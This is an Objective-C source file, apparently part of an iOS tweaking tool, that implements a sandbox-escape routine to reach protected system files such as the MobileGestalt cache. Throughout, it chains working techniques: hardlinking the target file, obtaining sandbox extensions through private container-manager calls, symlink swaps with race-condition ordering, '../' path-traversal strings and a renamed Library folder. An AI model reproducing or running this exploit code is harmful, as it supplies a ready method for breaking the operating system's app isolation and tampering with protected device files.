//
// worse_query.m
// Some API/return codes as forcequitOS/worse_query. GPL-3.0.
//

#import <Foundation/Foundation.h>
#include <dlfcn.h>
#include <stdlib.h>
#include <stdio.h>
#include <string.h>
#include <stdarg.h>
#include <errno.h>
#include <unistd.h>
#include <fcntl.h>
#include <dirent.h>
#include <sys/stat.h>
#include <xpc/xpc.h>
#include "worse_query.h"

static void wq_log(NSString *fmt, ...) NS_FORMAT_FUNCTION(1, 2);
static void wq_log(NSString *fmt, ...) {
    va_list a; va_start(a, fmt);
    NSString *m = [[NSString alloc] initWithFormat:fmt arguments:a];
    va_end(a);
    NSLog(@"[worse_query] %@", m);
    [[NSNotificationCenter defaultCenter] postNotificationName:@"GestaltX.worse_query.log"
                                                        object:nil userInfo:@{@"message": m}];
}

typedef void *(*fn_create)(void);
typedef void (*fn_setclass)(void *, uint64_t);
typedef void (*fn_setids)(void *, xpc_object_t);
typedef void (*fn_setpart)(void *, uint64_t);
typedef void (*fn_setdom)(void *, const char *);
typedef void (*fn_setflags)(void *, uint64_t);
typedef void *(*fn_result)(void *);
typedef void (*fn_qfree)(void *);
typedef char *(*fn_token)(void *);
// The real ABI is (container_object_t, bool consume). Declaring the second
// argument is what makes extension ownership deterministic.
typedef int64_t (*fn_activate)(void *, bool);
typedef void (*fn_ofree)(void *);
typedef int64_t (*fn_consume)(const char *);
typedef int (*fn_release)(int64_t);

static struct {
    void *lib;
    fn_create create; fn_setclass setclass; fn_setids setids; fn_setids setgids;
    fn_setpart setpart; fn_setdom setdom; fn_setflags setflags; fn_result result;
    fn_qfree qfree; fn_token token; fn_activate activate; fn_ofree ofree;
    fn_consume consume; fn_release release;
} A;
static BOOL loaded, loadFailed;
static uint64_t FLAGS[3]; static int FLAGN;
static int g_winner = -1;
static BOOL g_dead;

// Hardlink route: no sandbox extension at all. link() needs file-read-metadata
// on the source and file-write-create on the new directory only; the new path
// is the same inode, so reads and writes through it land in MobileGestalt's
// cache. Stored as a C buffer so no object lifetime is involved.
static char g_hlPathBuf[4096];

NSString *worse_query_hardlink_path(void) {
    return g_hlPathBuf[0] ? @(g_hlPathBuf) : nil;
}

static NSString *wq_link_file(NSString *target) {
    g_hlPathBuf[0] = '\0';
    struct stat st;
    if (lstat(target.fileSystemRepresentation, &st) != 0) return nil;
    if (!S_ISREG(st.st_mode)) return nil;              // directories: nothing to link

    NSString *dir = [NSTemporaryDirectory() stringByAppendingPathComponent:@"mg"];
    [[NSFileManager defaultManager] createDirectoryAtPath:dir
        withIntermediateDirectories:YES attributes:nil error:NULL];
    NSString *lp = [dir stringByAppendingPathComponent:target.lastPathComponent];

    struct stat ls;
    BOOL reused = NO;
    if (lstat(lp.fileSystemRepresentation, &ls) == 0) {
        if (ls.st_ino == st.st_ino && ls.st_dev == st.st_dev) {
            reused = YES;
        } else {
            unlink(lp.fileSystemRepresentation);
        }
    }
    if (!reused) {
        if (link(target.fileSystemRepresentation, lp.fileSystemRepresentation) != 0) {
            wq_log(@"hardlink: link errno=%d", errno);
            return nil;
        }
        if (lstat(lp.fileSystemRepresentation, &ls) != 0 ||
            ls.st_ino != st.st_ino || ls.st_dev != st.st_dev) {
            wq_log(@"hardlink: inode mismatch");
            unlink(lp.fileSystemRepresentation);
            return nil;
        }
    }

    // Prove the link is actually reachable and writable from inside the
    // sandbox before claiming success. Write access is what the caller needs.
    int fd = open(lp.fileSystemRepresentation, O_RDWR);
    if (fd < 0) {
        fd = open(lp.fileSystemRepresentation, O_RDONLY);
        if (fd < 0) {
            wq_log(@"hardlink: unreadable errno=%d", errno);
            unlink(lp.fileSystemRepresentation);
            return nil;
        }
        wq_log(@"hardlink: read-only");
    }
    char probe = 0;
    ssize_t got = read(fd, &probe, 1);
    close(fd);
    if (got <= 0) {
        wq_log(@"hardlink: empty read");
        unlink(lp.fileSystemRepresentation);
        return nil;
    }

    snprintf(g_hlPathBuf, sizeof(g_hlPathBuf), "%s", lp.fileSystemRepresentation);
    wq_log(@"hardlink: ok ino=%llu", (unsigned long long)ls.st_ino);
    return lp;
}

static BOOL wq_load(void) {
    if (loaded) return YES;
    if (loadFailed) return NO;
    A.lib = dlopen("/usr/lib/system/libsystem_containermanager.dylib", RTLD_NOW | RTLD_LOCAL);
    if (!A.lib) { wq_log(@"LOAD dlopen: %s", dlerror()); loadFailed = YES; return NO; }
    A.create = (fn_create) dlsym(A.lib, "container_query_create");
    A.setclass = (fn_setclass) dlsym(A.lib, "container_query_set_class");
    A.setids = (fn_setids) dlsym(A.lib, "container_query_set_identifiers");
    A.setgids = (fn_setids) dlsym(A.lib, "container_query_set_group_identifiers");
    A.setpart = (fn_setpart) dlsym(A.lib, "container_query_operation_set_part");
    A.setdom = (fn_setdom) dlsym(A.lib, "container_query_operation_set_part_domain");
    A.setflags = (fn_setflags) dlsym(A.lib, "container_query_operation_set_flags");
    A.result = (fn_result) dlsym(A.lib, "container_query_get_single_result");
    A.qfree = (fn_qfree) dlsym(A.lib, "container_query_free");
    A.token = (fn_token) dlsym(A.lib, "container_copy_sandbox_token");
    A.activate = (fn_activate) dlsym(A.lib, "container_object_sandbox_extension_activate");
    A.ofree = (fn_ofree) dlsym(A.lib, "container_free_object");
    A.consume = (fn_consume) dlsym(RTLD_DEFAULT, "sandbox_extension_consume");
    A.release = (fn_release) dlsym(RTLD_DEFAULT, "sandbox_extension_release");
    if (!A.create || !A.setclass || !A.setids || !A.setgids || !A.setpart ||
        !A.setflags || !A.result || !A.qfree || !A.consume || (!A.token && !A.activate)) {
        wq_log(@"LOAD missing symbol (dom=%d act=%d)", A.setdom != NULL, A.activate != NULL);
        loadFailed = YES; return NO;
    }
    wq_log(@"LOAD ok dom=%d act=%d free=%d", A.setdom != NULL, A.activate != NULL, A.ofree != NULL);
    loaded = YES; return YES;
}

static BOOL wq_openable(NSString *t, BOOL mustExist) {
    const char *p = t.fileSystemRepresentation; if (!p) return NO;
    struct stat st;
    if (stat(p, &st) != 0) {
        if (mustExist) return NO;
        wq_log(@"CREATE-UNVERIFIED");
        return YES;
    }
    if (S_ISDIR(st.st_mode)) { DIR *d = opendir(p); if (!d) return NO; closedir(d); return YES; }
    int fd = open(p, O_RDWR);
    if (fd >= 0) { close(fd); return YES; }
    fd = open(p, O_RDONLY);
    if (fd >= 0) { close(fd); wq_log(@"PARTIAL read-only"); return YES; }
    return NO;
}

typedef struct { NSString *path; NSString *bak; BOOL moved, linked; } swap_t;

static NSString *wq_unique(NSString *base) {
    NSFileManager *fm = [NSFileManager defaultManager];
    if (![fm fileExistsAtPath:base]) return base;
    for (int i = 1; i < 100; i++) {
        NSString *c = [base stringByAppendingFormat:@"-%d", i];
        if (![fm fileExistsAtPath:c]) return c;
    }
    return base;
}

// Adopt a backup stranded by a crashed run, so the cache is never orphaned.
static void wq_adopt_leftover(NSString *path) {
    NSFileManager *fm = [NSFileManager defaultManager];
    NSString *parent = [path stringByDeletingLastPathComponent];
    NSString *prefix = [[path lastPathComponent] stringByAppendingString:@".wq-"];
    struct stat st;
    BOOL isLink = (lstat(path.fileSystemRepresentation, &st) == 0) && S_ISLNK(st.st_mode);
    BOOL missing = (lstat(path.fileSystemRepresentation, &st) != 0);
    if (!isLink && !missing) return;

    for (NSString *name in [fm contentsOfDirectoryAtPath:parent error:nil]) {
        if (![name hasPrefix:prefix]) continue;
        NSString *cand = [parent stringByAppendingPathComponent:name];
        if (isLink) unlink(path.fileSystemRepresentation);
        if ([fm moveItemAtPath:cand toPath:path error:nil]) {
            wq_log(@"adopted leftover %@", name);
            return;
        }
    }
}

static BOOL swap_begin(NSString *root, NSString *rel, NSString *target, swap_t *s, NSString **err) {
    memset((void *)s, 0, sizeof(*s));
    NSFileManager *fm = [NSFileManager defaultManager];
    NSString *p = [root stringByAppendingPathComponent:rel];
    NSString *parent = [p stringByDeletingLastPathComponent];
    if (![fm fileExistsAtPath:parent])
        [fm createDirectoryAtPath:parent withIntermediateDirectories:YES attributes:nil error:nil];

    wq_adopt_leftover(p);

    struct stat st;
    if (lstat(p.fileSystemRepresentation, &st) == 0) {
        if (S_ISLNK(st.st_mode)) {
            if (unlink(p.fileSystemRepresentation) != 0) { *err = @"unlink link"; return NO; }
        } else {
            NSString *bak = wq_unique([p stringByAppendingFormat:@".wq-%d", getpid()]);
            if (![fm moveItemAtPath:p toPath:bak error:nil]) { *err = @"move part"; return NO; }
            s->bak = bak; s->moved = YES;
        }
    }
    s->path = p;
    if (symlink(target.fileSystemRepresentation, p.fileSystemRepresentation) != 0) {
        *err = @"symlink part";
        if (s->moved) { [fm moveItemAtPath:s->bak toPath:p error:nil]; s->moved = NO; }
        return NO;
    }
    s->linked = YES; return YES;
}

static void swap_end(swap_t *s) {
    if (!s->path) return;
    if (s->linked) unlink(s->path.fileSystemRepresentation);
    if (s->moved && s->bak) {
        if (![[NSFileManager defaultManager] moveItemAtPath:s->bak toPath:s->path error:nil])
            wq_log(@"RESTORE failed, backup %@", s->bak);
    }
}

enum { ID_GROUP, ID_BUNDLE, ID_SG, ID_GEOD, ID_MULTI };
enum { DOM_NONE, DOM_CACHES, DOM_ABS, DOM_STAGE, DOM_TRAV };
enum { ORDER_TOKEN, ORDER_ACTIVATE, ORDER_LATE };

typedef struct {
    const char *tag; uint64_t cls; int ident; uint64_t part;
    int dom; const char *swapRel; int order; int bothFlags;
} plan_t;

static const plan_t PLAN[] = {
    { "legacy-c7p3",     7, ID_GROUP,  3, DOM_NONE,   "Library/Caches",      ORDER_TOKEN,    0 },
    { "toctou-c7p3",     7, ID_GROUP,  3, DOM_NONE,   "Library/Caches",      ORDER_LATE,     0 },
    { "daemon-c13group",13, ID_GROUP,  3, DOM_NONE,   "Library/Caches",      ORDER_TOKEN,    0 },
    { "c7p0-dom",        7, ID_GROUP,  0, DOM_CACHES, "Library/Caches",      ORDER_TOKEN,    0 },
    { "c7-multiident",   7, ID_MULTI,  3, DOM_NONE,   "Library/Caches",      ORDER_TOKEN,    0 },
    { "c7p2-prefs",      7, ID_GROUP,  2, DOM_NONE,   "Library/Preferences", ORDER_TOKEN,    0 },
    { "c7p4-docs",       7, ID_GROUP,  4, DOM_NONE,   "Documents",           ORDER_TOKEN,    0 },
    { "c7p5-tmp",        7, ID_GROUP,  5, DOM_NONE,   "tmp",                 ORDER_TOKEN,    0 },
    { "c7p6-sysdata",    7, ID_GROUP,  6, DOM_NONE,   "SystemData",          ORDER_TOKEN,    0 },
    { "c7-absdom",       7, ID_GROUP,  3, DOM_ABS,    NULL,                  ORDER_TOKEN,    0 },
    { "c2-stage",        2, ID_BUNDLE, 3, DOM_STAGE,  NULL,                  ORDER_TOKEN,    0 },
    { "c2-absdom",       2, ID_BUNDLE, 3, DOM_ABS,    NULL,                  ORDER_TOKEN,    0 },
    { "c13-traversal",  13, ID_SG,     3, DOM_TRAV,   NULL,                  ORDER_TOKEN,    1 },
    { "c7-traversal",    7, ID_GROUP,  3, DOM_TRAV,   NULL,                  ORDER_TOKEN,    1 },
    { "c12-geod",       12, ID_GEOD,   3, DOM_NONE,   NULL,                  ORDER_TOKEN,    0 },
};
#define PLAN_N (sizeof(PLAN)/sizeof(PLAN[0]))

// Ownership rules, and why this order is the fix:
//  - container_query_get_single_result() hands back an object the caller owns.
//  - container_object_sandbox_extension_activate(obj, true) consumes the
//    extension, so the object no longer owns it: freeing the object after
//    that is safe, and the returned handle owns it from then on.
//  - the query is destroyed last, after the object it produced.
static int64_t wq_query(uint64_t cls, xpc_object_t sid, BOOL asGroup, uint64_t part,
                        const char *dom, uint64_t flags, BOOL activateFirst,
                        NSString *target, BOOL mustExist) {
    void *q = A.create(); if (!q) return -3;
    A.setclass(q, cls);
    if (asGroup) A.setgids(q, sid); else A.setids(q, sid);
    if (dom && A.setdom) A.setdom(q, dom);
    A.setpart(q, part);
    A.setflags(q, flags);

    void *obj = A.result(q);
    if (!obj) { A.qfree(q); return -5; }

    int64_t handle = -6;
    if (activateFirst && A.activate) {
        handle = A.activate(obj, true);          // consume: object drops ownership
    }
    if (handle < 0 && A.token) {
        char *tok = A.token(obj);
        if (tok) {
            handle = A.consume(tok);
            free(tok);
        }
    }
    if (handle < 0 && !activateFirst && A.activate) {
        int64_t h2 = A.activate(obj, true);
        if (h2 >= 0) handle = h2;
    }

    if (A.ofree) A.ofree(obj);
    A.qfree(q);

    if (handle >= 0 && !wq_openable(target, mustExist)) {
        wq_log(@"handle=%lld unverified", (long long)handle);
        if (A.release) A.release(handle);
        return -5;
    }
    return handle;
}

static int64_t wq_run(const plan_t *p, NSString *target, NSString *group, NSString *bundle,
                      NSString *home, BOOL mustExist) {
    if (p->dom != DOM_NONE && !A.setdom) return -1;

    xpc_object_t sid = nil; BOOL asGroup = YES;
    switch (p->ident) {
        case ID_GROUP: sid = xpc_string_create(group.UTF8String); break;
        case ID_BUNDLE: sid = xpc_string_create(bundle.UTF8String); asGroup = NO; break;
        case ID_SG: sid = xpc_string_create("systemgroup.com.apple.mobilegestaltcache"); break;
        case ID_GEOD: sid = xpc_string_create("com.apple.geod"); break;
        case ID_MULTI:
            sid = xpc_array_create(NULL, 0);
            if (sid) {
                xpc_array_set_string(sid, XPC_ARRAY_APPEND, group.UTF8String);
                xpc_array_set_string(sid, XPC_ARRAY_APPEND, "systemgroup.com.apple.mobilegestaltcache");
            }
            break;
    }
    if (!sid) { wq_log(@"%@ skip: identifier", @(p->tag)); return -1; }
    if ((p->ident == ID_GROUP || p->ident == ID_MULTI) && !group.length) return -1;
    if (p->ident == ID_BUNDLE && !bundle.length) return -1;

    NSString *stage = nil; NSString *domS = nil;
    if (p->dom == DOM_CACHES) domS = @"Library/Caches";
    else if (p->dom == DOM_ABS) domS = target;
    else if (p->dom == DOM_TRAV) {
        NSMutableString *d = [NSMutableString string];
        for (int i = 0; i < (p->cls == 7 ? 9 : 8); i++) [d appendString:@"../"];
        [d appendString:target];
        domS = d;
    } else if (p->dom == DOM_STAGE) {
        stage = [[home stringByAppendingPathComponent:@"Library/Caches"]
                 stringByAppendingPathComponent:[NSString stringWithFormat:@".wqstage-%d", getpid()]];
        NSFileManager *fm = [NSFileManager defaultManager];
        [fm createDirectoryAtPath:[stage stringByAppendingPathComponent:@"Library"]
            withIntermediateDirectories:YES attributes:nil error:nil];
        NSString *sc = [stage stringByAppendingPathComponent:@"Library/Caches"];
        rmdir(sc.fileSystemRepresentation);
        if (symlink(target.fileSystemRepresentation, sc.fileSystemRepresentation) != 0) {
            [fm removeItemAtPath:stage error:nil];
            return -4;
        }
        domS = [NSString stringWithFormat:@".wqstage-%d/Library/Caches", getpid()];
    }

    swap_t sw; memset((void *)&sw, 0, sizeof(sw));
    NSString *err = nil;
    NSString *root = group.length ? [[NSFileManager defaultManager]
        containerURLForSecurityApplicationGroupIdentifier:group].path : nil;
    BOOL needSwap = (p->swapRel != NULL) && root.length;
    NSString *swapRel = p->swapRel ? @(p->swapRel) : nil;

    if (needSwap && p->order != ORDER_LATE &&
        !swap_begin(root, swapRel, target, &sw, &err)) {
        wq_log(@"%@ swap-fail: %@", @(p->tag), err ?: @"?");
        if (stage) [[NSFileManager defaultManager] removeItemAtPath:stage error:nil];
        return -4;
    }

    int64_t handle = -1;
    int flagCount = p->bothFlags ? FLAGN : 1;
    for (int f = 0; f < flagCount && handle < 0; f++) {
        if (p->order == ORDER_LATE && needSwap && !sw.linked &&
            !swap_begin(root, swapRel, target, &sw, &err)) {
            wq_log(@"%@ late-swap-fail: %@", @(p->tag), err ?: @"?");
            break;
        }
        handle = wq_query(p->cls, sid, asGroup, p->part, domS.UTF8String,
                          FLAGS[f], p->order == ORDER_ACTIVATE, target, mustExist);
        wq_log(@"%@ f%d -> %lld", @(p->tag), f, (long long)handle);
    }

    swap_end(&sw);
    if (stage) [[NSFileManager defaultManager] removeItemAtPath:stage error:nil];
    return handle;
}

static int64_t wq_attempt_rung(size_t i, NSString *target, NSString *group, NSString *bundle,
                               NSString *home, BOOL mustExist) {
    if (i < PLAN_N) return wq_run(&PLAN[i], target, group, bundle, home, mustExist);
    uint64_t c = i - PLAN_N;
    if (c > 14 || c == 7 || c == 13) return -1;
    plan_t p = { "sweep", c, ID_GROUP, 3, DOM_NONE, "Library/Caches", ORDER_TOKEN, 0 };
    return wq_run(&p, target, group, bundle, home, mustExist);
}
#define RUNG_N (PLAN_N + 15)

int64_t worse_query(NSString *target, NSString *group, bool alt_flags, bool create_dir) {
    @autoreleasepool {
        wq_log(@"BEGIN %@", target);
        g_hlPathBuf[0] = '\0';
        if (!target.length) return -255;
        BOOL mustExist = !create_dir;
        if (mustExist) {
            struct stat st;
            if (lstat(target.fileSystemRepresentation, &st) != 0) { wq_log(@"missing"); return -255; }
        }

        // Hardlink first: no token needed, immune to whatever the daemon
        // refuses. Returns 0 and exposes the readable path via
        // worse_query_hardlink_path().
        if (wq_link_file(target)) { wq_log(@"HARDLINK route, no extension needed"); return 0; }

        if (!wq_load()) return -2;

        FLAGN = 0;
        if (alt_flags) FLAGS[FLAGN++] = 0x0800000000ULL;
        FLAGS[FLAGN++] = 0x8100000000ULL;
        FLAGS[FLAGN++] = 0x8000000000ULL;

        NSString *home = NSHomeDirectory();
        NSString *bundle = [[NSBundle mainBundle] bundleIdentifier] ?: @"";
        int64_t handle = -1;

        if (g_winner >= 0) {
            handle = wq_attempt_rung((size_t)g_winner, target, group, bundle, home, mustExist);
            if (handle >= 0) { wq_log(@"SUCCESS winner %d", g_winner); return handle; }
        }
        for (size_t i = 0; !g_dead && i < RUNG_N && handle < 0; i++) {
            if (g_winner >= 0 && (int)i == g_winner) continue;
            handle = wq_attempt_rung(i, target, group, bundle, home, mustExist);
            if (handle >= 0) { g_winner = (int)i; g_dead = NO; break; }
        }

        if (handle < 0 && bundle.length && !g_dead) {
            NSFileManager *fm = [NSFileManager defaultManager];
            NSString *lib = [home stringByAppendingPathComponent:@"Library"];
            NSString *bak = wq_unique([lib stringByAppendingFormat:@".wq-%d", getpid()]);
            if ([fm moveItemAtPath:lib toPath:bak error:nil]) {
                NSString *caches = [lib stringByAppendingPathComponent:@"Caches"];
                [fm createDirectoryAtPath:caches withIntermediateDirectories:YES attributes:nil error:nil];
                rmdir(caches.fileSystemRepresentation);
                if (symlink(target.fileSystemRepresentation, caches.fileSystemRepresentation) == 0) {
                    xpc_object_t sid = xpc_string_create(bundle.UTF8String);
                    for (int f = 0; f < FLAGN && handle < 0; f++)
                        handle = wq_query(2, sid, NO, 3, NULL, FLAGS[f], NO, target, mustExist);
                }
                unlink(caches.fileSystemRepresentation);
                [fm removeItemAtPath:lib error:nil];
                if (![fm moveItemAtPath:bak toPath:lib error:nil]) wq_log(@"Library restore failed");
            }
            wq_log(@"rename-library -> %lld", (long long)handle);
        }

        if (handle < 0) {
            g_dead = YES;
            wq_log(@"ALL-FAILED");
            return -5;
        }
        wq_log(@"SUCCESS %lld", (long long)handle);
        return handle;
    }
}

void worse_query_release(int64_t handle) {
    // 0 is the hardlink route: nothing was consumed, nothing to release.
    if (handle <= 0) return;
    if (!A.release) A.release = (fn_release)dlsym(RTLD_DEFAULT, "sandbox_extension_release");
    if (A.release) A.release(handle);
}
